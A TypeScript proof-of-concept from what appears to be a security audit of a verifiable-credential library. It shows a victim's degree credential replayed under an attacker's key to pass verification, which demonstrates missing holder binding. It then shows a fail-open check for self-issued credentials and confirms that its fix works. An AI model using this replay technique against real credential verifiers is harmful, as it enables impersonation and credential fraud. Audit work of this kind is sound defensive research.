/**
 * SECURITY AUDIT PoC — temporary file, safe to delete.
 * Demonstrates two findings against the real packages (no mocks).
 */
import { createHolderKey, generateEd25519, encodeDidKey } from "@privacylayer/core";
import {
  buildPresentationRequest,
  verifyPresentation,
  TrustRegistryClient,
  type DisclosedPresentation,
} from "@privacylayer/verifier-sdk";
import { IssuerService } from "@privacylayer/issuer-service/issuer";
import { Wallet } from "@privacylayer/wallet/core";

const AUDIENCE = "https://careers.demo/verify";

// ── Legitimate world ────────────────────────────────────────────────────────
const issuer = new IssuerService({ name: "KJ Somaiya", baseUrl: "https://issuer.demo" });
const victim = new Wallet();
const victimDid = victim.didFor(issuer.did);
const offer = issuer.createOffer(["UniversityDegreeCredential"], {
  degree: "B.Tech Computer Engineering",
  name: "Asha Verma",
  gpa: 8.7,
});
const issued = issuer.issue(victimDid, offer.offerId);
victim.storeCredential(issued, victimDid);

const registry = new TrustRegistryClient({
  version: 1,
  updated: new Date().toISOString(),
  entries: [{ did: issuer.did, name: "KJ Somaiya", role: "issuer" }],
});

// Supply the real status list so revocation is genuinely checked — otherwise
// the run would stop at the status gate and never exercise holder binding.
const statusLists = new Map([[issuer.statusListUrl, issuer.statusListObject()]]);

// Victim presents to Verifier A (e.g. Cloudflare) — legitimate.
const kpA = generateEd25519();
const reqA = buildPresentationRequest({
  verifierDid: encodeDidKey(kpA.publicKey),
  verifierSeed: kpA.secretKey,
  audience: AUDIENCE,
  purpose: "hiring",
  claims: [{ claim: "degree", purpose: "eligibility" }],
});
const respA = victim.respondToRequest(reqA);
const okA = verifyPresentation(respA.disclosed, reqA, { trustRegistry: registry, statusLists });
console.log(`[baseline] honest presentation verified: ${okA.verified} -> ${JSON.stringify(okA.claims)}`);

// ── FINDING 1: credential is a bearer token (no holder binding) ─────────────
// Verifier A now possesses the signed credential + disclosures. A replays them
// to Verifier B under an attacker-controlled holder DID.
const stolenCredential = respA.disclosed.presentation.verifiableCredential[0]!;
const stolenDisclosures = respA.disclosed.disclosures[0]!;

const kpB = generateEd25519();
const reqB = buildPresentationRequest({
  verifierDid: encodeDidKey(kpB.publicKey),
  verifierSeed: kpB.secretKey,
  audience: "https://other-employer.example/verify",
  purpose: "hiring",
  claims: [{ claim: "degree", purpose: "eligibility" }],
});

// Attacker uses a brand-new wallet/key they control — never saw the issuer.
const attackerKey = createHolderKey();
const { buildPresentation } = await import("@privacylayer/core");
const forgedVp = buildPresentation({
  holderDid: attackerKey.did,
  holderSeed: attackerKey.keyPair.secretKey,
  holderVerificationMethod: attackerKey.verificationMethod,
  credentials: [stolenCredential],
  request: reqB,
});
const forged: DisclosedPresentation = { presentation: forgedVp, disclosures: [stolenDisclosures] };
const resB = verifyPresentation(forged, reqB, { trustRegistry: registry, statusLists });

console.log(`\n[FINDING 1] credential subject id : ${stolenCredential.credentialSubject.id}`);
console.log(`[FINDING 1] presentation holder   : ${forgedVp.holder}`);
console.log(`[FINDING 1] different identities  : ${stolenCredential.credentialSubject.id !== forgedVp.holder}`);
console.log(`[FINDING 1] VERIFIED AS ATTACKER  : ${resB.verified} -> ${JSON.stringify(resB.claims)}`);

// ── FINDING 2: fail-open when options omitted (the ten-line example) ───────
const evilIssuer = new IssuerService({ name: "Totally Real University", baseUrl: "https://evil.test" });
const attacker2 = new Wallet();
const aDid = attacker2.didFor(evilIssuer.did);
const evilOffer = evilIssuer.createOffer(["UniversityDegreeCredential"], { degree: "PhD Astrophysics" });
attacker2.storeCredential(evilIssuer.issue(aDid, evilOffer.offerId), aDid);

const kpC = generateEd25519();
const reqC = buildPresentationRequest({
  verifierDid: encodeDidKey(kpC.publicKey),
  verifierSeed: kpC.secretKey,
  audience: AUDIENCE,
  purpose: "hiring",
  claims: [{ claim: "degree", purpose: "eligibility" }],
});
const respC = attacker2.respondToRequest(reqC);

console.log(`\n[FINDING 2 — FIXED] self-issued credential, issuer: ${evilIssuer.did.slice(0, 32)}…`);

// (a) Compile time: omitting the registry no longer type-checks. The original
//     `verifyPresentation(respC.disclosed, reqC)` is now a TS2554 error, which
//     is why this call has to go through `as unknown as` to run at all.
// (b) Runtime: JS callers who bypass the types still fail closed.
const resNoRegistry = verifyPresentation(
  respC.disclosed,
  reqC,
  undefined as unknown as Parameters<typeof verifyPresentation>[2],
);
console.log(`[FINDING 2 — FIXED] omitting registry -> verified: ${resNoRegistry.verified}`);
console.log(`[FINDING 2 — FIXED]   reason: ${resNoRegistry.reason}`);

// (c) With a real registry, the self-appointed issuer simply isn't in it.
const honestRegistry = new TrustRegistryClient({
  version: 1,
  updated: new Date().toISOString(),
  entries: [{ did: issuer.did, name: "KJ Somaiya", role: "issuer" }],
});
const resC = verifyPresentation(respC.disclosed, reqC, { trustRegistry: honestRegistry });
console.log(`[FINDING 2 — FIXED] with registry     -> verified: ${resC.verified}`);
console.log(`[FINDING 2 — FIXED]   reason: ${resC.reason}`);
